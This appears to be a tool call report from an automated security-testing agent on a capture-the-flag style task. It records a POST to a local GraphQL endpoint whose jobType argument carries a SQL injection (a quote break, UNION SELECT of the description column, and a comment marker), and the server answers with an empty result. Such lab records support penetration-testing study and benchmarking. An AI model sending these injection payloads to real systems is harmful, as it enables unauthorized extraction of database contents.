# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: union_extract_description_flag
- **Call ID**: 3IiaWmJUEa7WcYFJOT85J7jouHF

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'''' UNION SELECT id,2,description,4 FROM jobs-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "no"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (332 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 100

{"query":"{ jobs(jobType: \"normal'' UNION SELECT id,2,description,4 FROM jobs-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 175ns, connect: 287.858µs, server: 9.465859ms, total: 9.992603ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] response packet [size:147] saved to /home/djx/yakit-projects/temp/http-response-1718588129.txt
[info] response packet (147 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:04:36 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}
``````````

## STDERR

(empty)
